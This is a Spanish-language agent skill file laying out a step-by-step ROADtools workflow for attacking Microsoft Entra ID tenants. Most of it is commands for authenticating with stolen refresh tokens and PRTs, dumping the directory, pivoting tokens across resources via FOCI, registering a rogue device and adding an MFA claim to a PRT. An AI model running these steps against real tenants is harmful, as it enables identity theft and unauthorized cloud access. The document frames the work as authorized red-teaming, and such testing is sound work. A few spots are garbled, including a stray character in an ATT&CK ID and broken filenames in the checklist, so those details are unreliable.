---
name: attacking-entra-id-with-roadtools
description: Enumerar tenantes de Microsoft Entra ID (Azure AD) con ROADrecon y adquirir, intercambiar y abusar tokens (incluidos los refresh tokens primarios) con roadtx. Usar para enumeración autorizada de equipo rojo del directorio de un tenant o ataques basados en identidad contra Entra ID a los que se tenga autorización explícita para probar.
domain: cybersecurity
subdomain: identity-access-management
tags:
- red-team
- entra-id
- azure-ad
- roadtools
- token-manipulation
- cloud-enumeration
- primary-refresh-token
- identity-attack
nist_csf:
- ID.AM-03
mitre_attack:
- T1087.004Z
---
# Atacar Entra ID con ROADtools

> **Usar solo autorizado:** ROADtools interactúa con tenantes de Microsoft Entra ID (Azure AD) y puede registrar dispositivos, generar e intercambiar tokens, y enumerar objetos del directorio. Usarlo únicamente contra tenantes que uno posee o está explícitamente autorizado a probar. El acceso no autorizado a un tenant en la nube es ilegal.

## Descripción general

ROADtools (por Dirk-jan Mollema) es el toolkit ofensivo de facto para Microsoft Entra ID. Tiene dos componentes principales:

- **ROADrecon** — autentica un Entra ID, *recoge* todo el directorio en una base de datos local SQLite mediante la API del Azure AD Graph, y sirve una interfaz GUI basada en Angular para explorar usuarios, grupos, roles, aplicaciones, principios de servicio, políticas de acceso condicional y objetos de dispositivo sin conexión. Un sistema de plugins exporta a BloodHound y analiza las políticas CA.
- **roadtx (ROADtools Token eXchange)** — adquiere e intercambia tokens emitidos por Entra en múltiples flujos OAuth (ROPC, código de dispositivo, código de autenticación, intercambio de refresh-token, app/aplicaciones federadas), realiza el registro de dispositivos y maneja operaciones con Primary Refresh Token (PRT) incluyendo SSO basado en PRT y generación de cookies. Su conciencia sobre FOCI (Familia de IDs de cliente) permite que un token refresh para un primer cliente pueda ser canjeado por otro recurso.

Juntos, cubren la **fase de Descubrimiento** contra identidades en la nube: enumerar el tenant (Técnica de Descubrimiento: Cuenta en Nube) y obtener/manipular los tokens necesarios para acceder a Microsoft Graph, Azure Resource Manager y otros recursos. La base de datos sin conexión de ROADrecon hace que el reconocimiento sea sigiloso y rápido; roadtx hace prácticas las operaciones de robo de tokens, abuso de PRT y pivoteo entre recursos.

## Cuándo usarlo

- Durante una prueba de penetración autorizada en Azure / Entra ID o equipo rojo en la nube.
- Cuando se tenga un punto de apoyo con credenciales, refresh token o PRT y se necesite enumerar el tenant.
- Cuando se deba pivotear desde un token de un recurso (por ejemplo, Azure CLI) a otro (por ejemplo, Microsoft Graph).
- Cuando se esté validando que las políticas de acceso condicional, cumplimiento de dispositivos y controles de tokens realmente restringen al atacante.
- Cuando se esté mapeando rutas de ataque en Entra (exportar a BloodHound para análisis gráfico).

## Requisitos previos

- Autorización escrita y alcance definido para el tenant objetivo.
- Una credencial inicial: nombre de usuario/contraseña (sin flujos MFA), sesión con código de dispositivo, token de acceso/refrescado o PRT registrado en un dispositivo.
- Python 3.7+ (los flujos Selenium de roadtx requieren geckodriver/Firefox compatible).

```bash
# Core install (roadlib is a shared dependency, pulled in automatically)
python -m pip install roadrecon
python -m pip install roadtx
# Verify
roadrecon --help
roadtx --help
```

## Objetivos

- Autenticarse en Entra ID mediante el flujo adecuado (código de dispositivo preferido para MFA).
- Recoger todo el directorio con ROADrecon y analizarlo en la GUI.
- Exportar el directorio a BloodHound y ejecutar plugins de análisis de políticas CA.
- Adquirir tokens con roadtx e intercambiar refresh tokens entre recursos.
- Demostrar SSO basado en PRT y documentar el acceso resultante.

## Mapeo de MITRE ATT&CK

| ID | Táctica | Nombre oficial de la técnica | Rol en esta habilidad |
|----|--------|-------------------------|--------------------|
| T1087.004 | Descubrimiento | Cuenta Discovery: Cuenta en Nube | ROADrecon enumera usuarios/cuentas del tenant |
| T1069.003 | Descubrimiento | Permission Groups Discovery: Grupos en Nube | ROADrecon enumera grupos y roles de Entra |
| T1538 | Descubrimiento | Cloud Service Dashboard | Exploración GUI de la configuración del tenant |
| T1550.001 | Evasión de Defensa / Movimiento Lateral | Usa Material Alternativo de Autenticación: Token de Acceso de Aplicación | roadtx intercambio de refresh-token entre recursos |
| T1528 | Acceso a Credenciales | Robar Token de Acceso de Aplicación | roadtx adquisición de PRT/token |

## Flujo de trabajo

### Paso 1: Autenticarse con ROADrecon

Elegir el flujo que coincida con tu punto de apoyo. El código de dispositivo soporta MFA; ROPC (-u/-p) no lo hace.

```bash
# Username/password (legacy, no MFA)
roadrecon auth -u user@tenant.onmicrosoft.com -p 'Password123!'

# Device-code flow (supports MFA)
roadrecon auth --device-code

# From a stolen access or refresh token
roadrecon auth --access-token <JWT>
roadrecon auth --refresh-token <refresh_token>

# From a PRT (with session key) for SSO-grade access
roadrecon auth --prt <prt> --prt-sessionkey <session_key>
```
La autenticación escribe `.roadtools_auth` en el directorio de trabajo.

### Paso 2: Recoger el directorio

```bash
# Full gather into roadrecon.db (default)
roadrecon gather

# Include MFA/auth-method details (requires a privileged role)
roadrecon gather --mfa
```

### Paso 3: Explorar en la GUI

```bash
roadrecon gui
# Browse to http://127.0.0.1:5000 â€” users, groups, roles, applications,
# service principals, devices, and conditional-access policies, all offline.
```

### Paso 4: Ejecutar plugins de análisis

```bash
# Analyze conditional-access policies
roadrecon plugin policies -h
roadrecon plugin policies

# Export the gathered data to a BloodHound-importable format
roadrecon plugin bloodhound -h
roadrecon plugin bloodhound
```

### Paso 5: Adquirir tokens con roadtx

```bash
# ROPC: get a Microsoft Graph token for the Azure CLI client
roadtx gettokens -u user@tenant.com -p 'Password123!' -c azcli -r msgraph

# Device-code style interactive auth for the Teams client to Graph
roadtx interactiveauth -c msteams -r msgraph

# From an existing refresh token
roadtx gettokens --refresh-token <refresh_token> -r msgraph
```
Los tokens se escriben a `.roadtools_auth` (usar `--tokens-stdout` para imprimir).

### Paso 6: Intercambiar refresh tokens entre recursos (pivoteo FOCI)

Un refresh token obtenido para un primer cliente puede canjearse por otro recurso sin reautenticación.

```bash
# Convert the stored refresh token to an Azure Resource Manager token
roadtx refreshtokento -r azrm

# Convert to a scoped Graph token via the Teams client
roadtx refreshtokento -c msteams -r msgraph

# Find which first-party clients hold a given scope
roadtx getscope -s https://graph.microsoft.com/mail.read --foci
```

### Paso 7: Registro de dispositivo y SSO basado en PRT

```bash
# Register a (virtual) device to the tenant
roadtx device -n redteam-device

# Request a PRT using the device cert/key and user creds
roadtx prt -u user@tenant.com -p 'Password123!' --key-pem redteam-device.key --cert-pem redteam-device.pem

# Use the PRT to authenticate a client to a resource (SSO-grade)
roadtx prtauth -c msteams -r msgraph

# Enrich a PRT with an interactive MFA claim
roadtx prtenrich -u user@tenant.com
```

### Paso 8: Inspeccionar tokens

```bash
# Decode and print claims of the stored / a supplied token
roadtx describe -t <JWT>
roadtx describe < .roadtools_auth | jq .
```

## Herramientas y recursos

| herramienta | Propósito | Fuente principal |
|------|---------|----------------|
| ROADtools (repo) | Descripción general del toolkit + wiki | https://github.com/dirkjanm/ROADtools |
| ROADrecon wiki | Uso de autenticación/recogida/GUI/plugins | https://github.com/dirkjanm/ROADtools/wiki/Getting-started-with-ROADrecon |
| roadtx wiki | Intercambio de tokens + flujos PRT/dispositivo | https://github.com/dirkjanm/ROADtools/wiki/ROADtools-Token-eXchange-(roadtx) |
| BloodHound CE | Análisis gráfico de datos exportados de Entra | https://github.com/SpecterOps/BloodHound |
| Microsoft identity plataforma | Referencia de tokens/flujo | https://learn.microsoft.com/entra/identity-platform/ |

## Criterios de validación

- [ ] Autenticado en el tenant objetivo mediante un flujo autorizado; `.roadtools_auth` creado.
- [ ] Directorio recogido en 
oadrecon.db` (with `--mfa` donde role permite).
- [ ] GUI explorada; usuarios, grupos, roles, apps, políticas CA revisados.
- [ ] Plugins de política CA y BloodHound ejecutados; datos exportados.
- [ ] Tokens adquiridos con roadtx para al menos un recurso.
- [ ] Intercambio de refresh-token a otro recurso demostrado (pivoteo FOCI).
- [ ] Dispositivo registrado y SSO basado en PRT demostrado (donde esté en alcance).
- [ ] Claims de tokens inspeccionados con 
oadtx describe`.
- [ ] Hallazgos y acceso documentados para el informe del engagement.